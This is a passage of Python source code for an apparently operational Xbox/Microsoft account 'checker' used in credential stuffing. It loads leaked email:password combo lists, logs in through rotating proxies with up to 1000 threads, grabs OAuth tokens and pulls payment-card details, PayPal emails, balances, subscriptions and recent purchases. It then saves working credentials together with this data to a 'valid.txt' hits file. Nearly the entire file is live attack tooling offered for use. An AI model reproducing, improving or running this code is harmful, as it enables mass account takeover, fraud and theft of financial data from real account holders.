                self.captured_data.paypal_email = paypal_email
            
            return True
            
        except Exception as e:
            return False

    def get_subscription_info(self, token: str) -> bool:
        """Get subscription/transaction information"""
        try:
            url = "https://paymentinstruments.mp.microsoft.com/v6.0/users/me/paymentTransactions"
            
            headers = {
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/88.0.4324.96 Safari/537.36",
                "Pragma": "no-cache",
                "Accept": "application/json",
                "Accept-Encoding": "gzip, deflate, br",
                "Accept-Language": "en-US,en;q=0.9",
                "Authorization": f'MSADELEGATE1.0="{token}"',
                "Connection": "keep-alive",
                "Content-Type": "application/json",
                "Host": "paymentinstruments.mp.microsoft.com",
                "ms-cV": "FbMB+cD6byLL1mn4W/NuGH.2",
                "Origin": "https://account.microsoft.com",
                "Referer": "https://account.microsoft.com/",
                "Sec-Fetch-Dest": "empty",
                "Sec-Fetch-Mode": "cors",
                "Sec-Fetch-Site": "same-site",
                "Sec-GPC": "1"
            }
            
            response = self.session.get(url, headers=headers, timeout=30)
            source = response.text
            
            # Parse JSON response
            import json
            from datetime import datetime, timedelta
            
            try:
                data = json.loads(source)
            except json.JSONDecodeError:
                return False
            
            # Xbox Game Pass and Microsoft 365 product IDs
            service_product_ids = {
                "CFQ7TTC0KHS0": "Xbox Game Pass Ultimate",
                "CFQ7TTC0K5DJ": "Xbox Game Pass Essential", 
                "CFQ7TTC0KGQ8": "Xbox Game Pass for PC",
                "9NPH01J3X999": "Xbox Game Pass for Console",
                "CFQ7TTC0K5BF": "Microsoft 365 Personal",
                "CFQ7TTC11Z3Q": "Microsoft 365 Premium",
                "CFQ7TTC0K7Q8": "Microsoft 365 Family",
                "CFQ7TTC0K6L8": "Microsoft 365 Basic"
            }
            
            services = []
            recent_purchases = []
            total_purchase_amount = 0.0
            purchase_currency = None
            
            # Check for active subscriptions
            if 'subscriptions' in data:
                for subscription in data['subscriptions']:
                    recurrence_state = subscription.get('recurrenceState', '')
                    product_id = subscription.get('productId', '')
                    
                    # Only consider Active subscriptions with known product IDs
                    if recurrence_state == 'Active' and product_id in service_product_ids:
                        service_name = service_product_ids[product_id]
                        services.append(service_name)
            
            # Check orders for recent purchases (last 3 days)
            if 'orders' in data:
                cutoff_date = datetime.now() - timedelta(days=3)
                
                for order in data['orders']:
                    refunded_date = order.get('refundedDate', '')
                    ordered_date_str = order.get('orderedDate', '')
                    
                    # Check if order is not refunded
                    if refunded_date == '0001-01-01T00:00:00':
                        # Check if order is recent (last 3 days)
                        if ordered_date_str:
                            try:
                                ordered_date = datetime.fromisoformat(ordered_date_str.replace('Z', '+00:00'))
                                if ordered_date.replace(tzinfo=None) < cutoff_date:
                                    continue  # Skip old orders
                            except:
                                continue
                        
                        # Check if this is a regular purchase (not a subscription service)
                        if 'orderLineItems' in order:
                            for item in order['orderLineItems']:
                                item_product_id = item.get('productId', '')
                                item_description = item.get('description', '')
                                amount = item.get('totalAmount', 0)
                                currency = item.get('currency', '')
                                
                                # Only add to recent purchases if it's not a subscription service
                                if item_product_id not in service_product_ids and item_description:
                                    recent_purchases.append(item_description)
                                
                                # Add to total purchase amount for all items
                                if amount and currency:
                                    if purchase_currency is None:
                                        purchase_currency = currency
                                    
                                    if currency == purchase_currency:
                                        total_purchase_amount += float(amount)
            
            # Set subscription data
            if services:
                # Remove duplicates and limit to 3
                unique_services = list(dict.fromkeys(services))[:3]
                for i, service_name in enumerate(unique_services):
                    service_info = f"[ Service: {service_name} ]"
                    
                    if i == 0:
                        self.captured_data.subscription_1 = service_info
                    elif i == 1:
                        self.captured_data.subscription_2 = service_info
                    elif i == 2:
                        self.captured_data.subscription_3 = service_info
            
            # Set recent purchases data
            if recent_purchases and total_purchase_amount > 0:
                purchase_count = len(recent_purchases)
                total_cost = f"{total_purchase_amount:.2f} {purchase_currency}" if purchase_currency else ""
                
                # Find next available subscription slot or use subscription_3
                if not services:
                    self.captured_data.subscription_1 = f"[ Recent Purchases: {purchase_count} | Total Cost: {total_cost} ]"
                elif len(services) == 1:
                    self.captured_data.subscription_2 = f"[ Recent Purchases: {purchase_count} | Total Cost: {total_cost} ]"
                elif len(services) == 2:
                    self.captured_data.subscription_3 = f"[ Recent Purchases: {purchase_count} | Total Cost: {total_cost} ]"
                # If all 3 slots are taken by services, recent purchases info is not shown
            
            return True
            
        except Exception as e:
            return False

    def check_account(self, email: str, password: str) -> Tuple[CheckResult, CapturedData]:
        """Main method to check an Xbox/Microsoft account"""
        self.captured_data = CapturedData()
        
        if not self.ensure_valid_proxy():
            pass
        
        self.download_driver()
        
        success, login_data = self.login_step1(email, password)
        if not success:
            return CheckResult.FAILURE, self.captured_data
        
        result, response = self.login_step2(email, password, login_data)
        
        if result != CheckResult.SUCCESS:
            return result, self.captured_data
        
        token = self.get_oauth_token()
        if not token:
            return CheckResult.CUSTOM, self.captured_data
        
        logger.log(f"🫆Got Token for [{email}]")
        
        self.get_payment_info(token, email, password)
        
        self.get_subscription_info(token)
        
        return CheckResult.SUCCESS, self.captured_data

    def format_hit_info(self, email: str, password: str, result: CheckResult, proxy: str = "N/A") -> str:
        """Format hit information as per config HitInfoFormat"""
        captured_string = self._format_captured_data()
        return f"[{result.value}][{proxy}] {email}:{password} - [{captured_string}]"

    def _format_captured_data(self) -> str:
        """Format captured data for display"""
        parts = []
        
        if self.captured_data.date_registered:
            parts.append(f"Date Registered: {self.captured_data.date_registered}")
        if self.captured_data.balance:
            parts.append(f"Balance: {self.captured_data.balance}")
        if self.captured_data.cc_info:
            parts.append(f"CC Info: {self.captured_data.cc_info}")
        if self.captured_data.paypal_email:
            parts.append(f"PayPal Email: {self.captured_data.paypal_email}")
        if self.captured_data.subscription_1:
            parts.append(f"Subscription 1: {self.captured_data.subscription_1}")
        if self.captured_data.subscription_2:
            parts.append(f"Subscription 2: {self.captured_data.subscription_2}")
        if self.captured_data.subscription_3:
            parts.append(f"Subscription 3: {self.captured_data.subscription_3}")
        
        return " | ".join(parts) if parts else "No data captured"

class ThreadSafeFileWriter:
    """Thread-safe file writer for valid accounts"""
    def __init__(self, filename: str = "valid.txt"):
        self.filename = filename
        self.lock = threading.Lock()
        try:
            with open(filename, 'x', encoding='utf-8') as f:
                f.write("")
        except FileExistsError:
            pass
    
    def write_valid(self, email: str, password: str, captured_data: CapturedData):
        """Thread-safe write to valid file"""
        with self.lock:
            try:
                parts = []
                
                if captured_data.cc_info:
                    cc_info = captured_data.cc_info
                    if "CC:" in cc_info and "CC Last4Digit:" in cc_info:
                        cc_type = cc_info.split("CC: ")[1].split(" |")[0] if "CC: " in cc_info else "Card"
                        last4 = cc_info.split("CC Last4Digit: ")[1].split(" |")[0] if "CC Last4Digit: " in cc_info else "****"
                        parts.append(f"{cc_type} •••• {last4}")
                        
                        if "CC expiryMonth:" in cc_info and "CC ExpYear:" in cc_info:
                            month = cc_info.split("CC expiryMonth: ")[1].split(" |")[0] if "CC expiryMonth: " in cc_info else ""
                            year = cc_info.split("CC ExpYear: ")[1].split(" |")[0] if "CC ExpYear: " in cc_info else ""
                            if month and year:
                                parts.append(f"Expires: {month} {year}")
                
                if captured_data.paypal_email:
                    parts.append(f"Paypal: {captured_data.paypal_email}")
                
                if captured_data.balance:
                    parts.append(f"Balance: ({captured_data.balance})")
                
                if captured_data.country:
                    parts.append(f"Country: {captured_data.country}")
                
                services = []
                recent_purchases = None
                recent_cost = ""
                
                def map_service_name(raw_name):
                    """Map raw service names to proper display names"""
                    if not raw_name:
                        return None
                    
                    raw_lower = raw_name.lower()
                    
                    if any(x in raw_lower for x in ['365 basic', 'office basic', 'basic']):
                        return "Microsoft 365 Basic"
                    elif any(x in raw_lower for x in ['365 premium', 'office premium', 'premium']):
                        return "Microsoft 365 Premium"
                    elif any(x in raw_lower for x in ['365 family', 'office family', 'family']):
                        return "Microsoft 365 Family"
                    elif any(x in raw_lower for x in ['365 personal', 'office personal', 'personal']):
                        return "Microsoft 365 Personal"
                    
                    elif any(x in raw_lower for x in ['game pass ultimate', 'ultimate']):
                        return "Xbox Game Pass Ultimate"
                    elif any(x in raw_lower for x in ['game pass premium', 'premium']):
                        return "Xbox Game Pass Premium"
                    elif any(x in raw_lower for x in ['game pass standard', 'standard']):
                        return "Xbox Game Pass Standard"
                    elif any(x in raw_lower for x in ['game pass essential', 'essential']):
                        return "Xbox Game Pass Essential"
                    elif any(x in raw_lower for x in ['game pass core', 'core']):
                        return "Game Pass Core"
                    elif any(x in raw_lower for x in ['pc game pass', 'pc pass']):
                        return "PC Game Pass"
                    elif any(x in raw_lower for x in ['xbox game pass', 'game pass']):
                        return "Xbox Game Pass"
                    
                    elif 'xbox' in raw_lower and 'gold' in raw_lower:
                        return "Game Pass Core"
                    elif 'xbox' in raw_lower:
                        return "Xbox Game Pass Ultimate"
                    
                    else:
                        return raw_name if raw_name.strip() else None
                
                # Parse subscription_1
                if captured_data.subscription_1:
                    sub1 = captured_data.subscription_1
                    if "[ Service: " in sub1:
                        service_name = sub1.split("[ Service: ")[1].split(" ]")[0] if "[ Service: " in sub1 else ""
                        if service_name:
                            services.append(service_name)
                    elif "[ Recent Purchases: " in sub1:
                        purchase_count = sub1.split("[ Recent Purchases: ")[1].split(" |")[0] if "[ Recent Purchases: " in sub1 else ""
                        total_cost = sub1.split("Total Cost: ")[1].split(" ]")[0] if "Total Cost: " in sub1 else ""
                        if purchase_count:
                            recent_purchases = purchase_count
                        if total_cost:
                            recent_cost = total_cost
                
                # Parse subscription_2
                if captured_data.subscription_2:
                    sub2 = captured_data.subscription_2
                    if "[ Service: " in sub2:
                        service_name = sub2.split("[ Service: ")[1].split(" ]")[0] if "[ Service: " in sub2 else ""
                        if service_name:
                            services.append(service_name)
                    elif "[ Recent Purchases: " in sub2:
                        purchase_count = sub2.split("[ Recent Purchases: ")[1].split(" |")[0] if "[ Recent Purchases: " in sub2 else ""
                        total_cost = sub2.split("Total Cost: ")[1].split(" ]")[0] if "Total Cost: " in sub2 else ""
                        if purchase_count:
                            recent_purchases = purchase_count
                        if total_cost:
                            recent_cost = total_cost
                
                # Parse subscription_3
                if captured_data.subscription_3:
                    sub3 = captured_data.subscription_3
                    if "[ Service: " in sub3:
                        service_name = sub3.split("[ Service: ")[1].split(" ]")[0] if "[ Service: " in sub3 else ""
                        if service_name:
                            services.append(service_name)
                    elif "[ Recent Purchases: " in sub3:
                        purchase_count = sub3.split("[ Recent Purchases: ")[1].split(" |")[0] if "[ Recent Purchases: " in sub3 else ""
                        total_cost = sub3.split("Total Cost: ")[1].split(" ]")[0] if "Total Cost: " in sub3 else ""
                        if purchase_count:
                            recent_purchases = purchase_count
                        if total_cost:
                            recent_cost = total_cost
                
                if services:
                    parts.append(f"Services: {', '.join(services)}")
                
                # recent_purchases and recent_cost are already set above during parsing
                
                if recent_cost and recent_purchases:
                    parts.append(f"Recent Purchases ({recent_purchases}) & Cost ({recent_cost})")
                elif recent_cost:
                    parts.append(f"Recent Cost ({recent_cost})")
                elif recent_purchases:
                    parts.append(f"Recent Purchases ({recent_purchases})")
                
                if parts:
                    output_line = f"{email}:{password} | {' | '.join(parts)}\n"
                else:
                    output_line = f"{email}:{password} | No additional data\n"
                
                with open(self.filename, 'a', encoding='utf-8') as f:
                    f.write(output_line)
                    
            except Exception as e:
                pass

def check_single_account(args) -> Tuple[str, str, CheckResult, CapturedData, str]:
    """Worker function for checking a single account"""
    email, password, thread_id, proxy_manager = args
    checker = XBOXChecker(thread_id, proxy_manager)
    
    try:
        result, captured_data = checker.check_account(email, password)
        
        # Get proxy info for logging
        proxy_info = "No Proxy"
        if checker.current_proxy:
            proxy_url = checker.current_proxy.get('http', '')
            if proxy_url:
                # Extract just the IP:PORT part for cleaner logging
                if '@' in proxy_url:
                    proxy_info = proxy_url.split('@')[1]
                else:
                    proxy_info = proxy_url.replace('http://', '').replace('https://', '')
        
        return email, password, result, captured_data, proxy_info
    except Exception as e:
        return email, password, CheckResult.FAILURE, CapturedData(), "No Proxy"
    finally:
        checker.session.close()

class XBOXCheckerManager:
    """Manager class for high-speed concurrent checking"""
    
    def __init__(self):
        self.progress_file = "progress.txt"
        self.proxy_manager = ProxyManager()
    
    def load_progress(self) -> int:
        """Load last processed line number from progress file"""
        try:
            with open(self.progress_file, 'r', encoding='utf-8') as f:
                content = f.read().strip()
                if content:
                    return int(content)
        except FileNotFoundError:
            pass
        except Exception as e:
            pass
        return 0
    
    def save_progress(self, line_num: int):
        """Save current line number to progress file"""
        try:
            with open(self.progress_file, 'w', encoding='utf-8') as f:
                f.write(str(line_num))
        except Exception as e:
            pass
    
    def reset_progress(self):
        """Reset progress file"""
        try:
            with open(self.progress_file, 'w', encoding='utf-8') as f:
                f.write("0")
        except Exception as e:
            pass
    
    def load_combos(self, filename: str = "combos.txt", start_line: int = 0) -> List[Tuple[str, str, int]]:
        """Load email:password combos from file with line numbers"""
        logger.log(f"📂 Loading combos from {filename}...")
        combos = []
        try:
            with open(filename, 'r', encoding='utf-8') as f:
                for line_num, line in enumerate(f, 1):
                    if line_num <= start_line:
                        continue
                    
                    line = line.strip()
                    if not line or ':' not in line:
                        continue
                    
                    parts = line.split(':', 1)
                    if len(parts) == 2:
                        email, password = parts
                        combos.append((email.strip(), password.strip(), line_num))
                    else:
                        continue
            
            logger.log(f"✅ Loaded {len(combos):,} combos successfully")
            return combos
            
        except FileNotFoundError:
            return []
        except Exception as e:
            return []

    def load_all_combos(self, filename: str = "combos.txt") -> List[Tuple[str, str, int]]:
        """Load ALL email:password combos from file for batch processing"""
        combos = []
        try:
            with open(filename, 'r', encoding='utf-8') as f:
                for line_num, line in enumerate(f, 1):
                    line = line.strip()
                    if not line or ':' not in line:
                        continue
                    
                    parts = line.split(':', 1)
                    if len(parts) == 2:
                        email, password = parts
                        combos.append((email.strip(), password.strip(), line_num))
            
            return combos
            
        except FileNotFoundError:
            logger.log(f"❌ File not found: {filename}")
            return []
        except Exception as e:
            logger.log(f"❌ Error loading combos: {e}")
            return []

    def create_batches(self, combos: List[Tuple[str, str, int]], batch_size: int) -> List[List[Tuple[str, str, int]]]:
        """Split combos into optimized batches"""
        batches = []
        for i in range(0, len(combos), batch_size):
            batch = combos[i:i + batch_size]
            batches.append(batch)
        
        return batches

    def process_batch(self, batch: List[Tuple[str, str, int]], batch_num: int, total_batches: int, 
                     stats: 'ThreadSafeStats', file_writer: 'ThreadSafeFileWriter', max_workers: int) -> int:
        """Process a single batch of accounts with optimal concurrency"""

        
        max_line_num = 0
        
        work_args = [(email, password, i % max_workers, line_num) for i, (email, password, line_num) in enumerate(batch)]
        
        with ThreadPoolExecutor(max_workers=max_workers) as executor:
            future_to_account = {
                executor.submit(check_single_account, (email, password, thread_id, self.proxy_manager)): (email, line_num) 
                for email, password, thread_id, line_num in work_args
            }
            
            for future in as_completed(future_to_account):
                email, line_num = future_to_account[future]
                
                max_line_num = max(max_line_num, line_num)
                
                try:
                    result_data = future.result()
                    email, password, result, captured_data, proxy_info = result_data
                    
                    stats.increment(result)
                    
                    if result == CheckResult.SUCCESS:
                        file_writer.write_valid(email, password, captured_data)
                        # Reduce logging frequency - only log every 10th valid account to reduce I/O
                        if stats.valid_count % 10 == 1:  # Log 1st, 11th, 21st, etc.
                            logger.log(f"✅ Valid [{email}] - {proxy_info}")
                        
                except Exception as e:
                    logger.log(f"❌ Error processing result: {str(e)}")
                    stats.increment(CheckResult.FAILURE)
        
        return max_line_num

    def run_batch_checker(self, combos_file: str = "combos.txt", valid_file: str = "valid.txt", 
                         max_workers: int = 1000, target_cpm: int = 10000, batch_size: int = None, 
                         reset_progress: bool = False):
        """Ultra-high-speed batch-based checker optimized for 10k+ CPM"""
        
        if reset_progress:
            self.reset_progress()
            start_line = 0
        else:
            start_line = self.load_progress()
        
        all_combos = self.load_all_combos(combos_file)
        if not all_combos:
            logger.log("❌ No combos loaded. Exiting.")
            return
        
        if start_line > 0:
            all_combos = [combo for combo in all_combos if combo[2] > start_line]
            logger.log(f"🔄 Resuming from line {start_line}, {len(all_combos):,} combos remaining")
        
        if not batch_size:
            # Optimized batch size calculation for high-speed processing
            batch_size = max(500, min(2000, len(all_combos) // 100))
        
        batches = self.create_batches(all_combos, batch_size)
        
        stats = ThreadSafeStats()
        file_writer = ThreadSafeFileWriter(valid_file)
        
        working_proxies, failed_proxies = self.proxy_manager.get_proxy_count()
        logger.log(f"\n🚀 Xbox Account Checker - BATCH MODE (Ultra High Speed)")
        logger.log(f"📊 Target CPM: {target_cpm:,}")
        logger.log(f"🔧 Max Workers: {max_workers}")
        logger.log(f"📦 Batch Size: {batch_size}")
        logger.log(f"📡 Proxies loaded: {working_proxies} working")
        logger.log(f"📁 Combos file: {combos_file}")
        logger.log(f"💾 Valid file: {valid_file}")
        logger.log(f"📈 Total accounts to check: {len(all_combos):,}")
        logger.log(f"📦 Total batches: {len(batches):,}")
        if start_line > 0:
            logger.log(f"🔄 Resuming from line: {start_line}")
        logger.log(f"📊 Statistics display interval: 60 seconds")
        logger.log("=" * 60)
        
        def progress_display():
            last_display_time = time.time()
            time.sleep(60)  # Wait 60 seconds before first display
            while not getattr(progress_display, 'stop', False):
                current_time = time.time()
                if current_time - last_display_time >= 60:  # Only display every 60 seconds
                    current_stats = stats.get_stats()
                    progress_percent = round((current_stats['total'] / len(all_combos)) * 100, 1) if len(all_combos) > 0 else 0
                    logger.log(f"\n[🔨CPM: {current_stats['cpm']}] 💰Checked: {current_stats['total']} | "
                          f"✅ Valid: {current_stats['valid']} | 🔒Custom: {current_stats['custom']} | "
                          f"🧑🏽‍💻Progress: {progress_percent}%")
                    last_display_time = current_time
                time.sleep(1)  # Check every second but only display every 60 seconds
        
        progress_thread = threading.Thread(target=progress_display, daemon=True)
        progress_thread.start()
        
        try:
            for batch_num, batch in enumerate(batches, 1):
                # Only log batch start for first few batches to reduce I/O
                if batch_num <= 5 or batch_num % 50 == 0:
                    logger.log(f"🔄 Starting batch {batch_num}/{len(batches)}")
                
                max_line_completed = self.process_batch(batch, batch_num, len(batches), stats, file_writer, max_workers)
                
                # Save progress less frequently to reduce I/O - every 10 batches or last batch
                if batch_num % 10 == 0 or batch_num == len(batches):
                    self.save_progress(max_line_completed)
                
                # Remove the sleep delay between batches - this was causing major bottleneck
                # time.sleep(0.1)  # REMOVED - was adding ~49 seconds total delay for 490 batches
                
                # Only log batch completion for first few batches or every 50th batch
                if batch_num <= 5 or batch_num % 50 == 0:
                    current_stats = stats.get_stats()
                    batch_progress = round((current_stats['total'] / len(all_combos)) * 100, 1) if len(all_combos) > 0 else 0
                    logger.log(f"✅ Batch {batch_num}/{len(batches)} complete - [🔨CPM: {current_stats['cpm']}] 🧑🏽‍💻Progress: {batch_progress}%")
                        
        except KeyboardInterrupt:
            print("\n\nStopping batch checker...")
            
        finally:
            progress_display.stop = True
            progress_thread.join(timeout=1)
            
            final_stats = stats.get_stats()
            logger.log("=" * 60)
            logger.log(f"✅ BATCH CHECKING COMPLETED")
            final_progress = round((final_stats['total'] / len(all_combos)) * 100, 1) if len(all_combos) > 0 else 0
            logger.log(f"📊 Final Stats - [🔨CPM: {final_stats['cpm']}] 💰Checked: {final_stats['total']} | ✅ Valid: {final_stats['valid']} | 🔒Custom: {final_stats['custom']} | 🧑🏽‍💻Progress: {final_progress}%")
            logger.log("=" * 60)


if __name__ == "__main__":
    manager = XBOXCheckerManager()
    
    manager.run_batch_checker(
        combos_file="combos.txt",
        valid_file="valid.txt", 
        max_workers=1000,
        target_cpm=3000,
        batch_size=1000,
        reset_progress=False
    )